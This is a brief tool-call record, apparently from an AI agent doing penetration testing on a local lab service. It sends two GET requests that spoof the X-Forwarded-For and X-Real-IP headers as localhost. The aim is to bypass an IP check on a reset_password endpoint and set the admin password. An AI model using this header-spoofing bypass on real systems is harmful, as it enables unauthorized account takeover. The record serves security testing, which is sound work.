# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"xff_127","params":{"headers":{"X-Forwarded-For":"127.0.0.1"},"method":"GET","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32933/reset_password?username=admin\u0026newpassword=NewAdmin123!"},"reason":"尝试 X-Forwarded-For 伪造 localhost","tool_name":"do_http_request"},{"identifier":"xrealip_127","params":{"headers":{"X-Real-IP":"127.0.0.1"},"method":"GET","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32933/reset_password?username=admin\u0026newpassword=NewAdmin123!"},"reason":"尝试 X-Real-IP 伪造 localhost","tool_name":"do_http_request"}],"identifier":"test_localhost_header_bypass"}
```

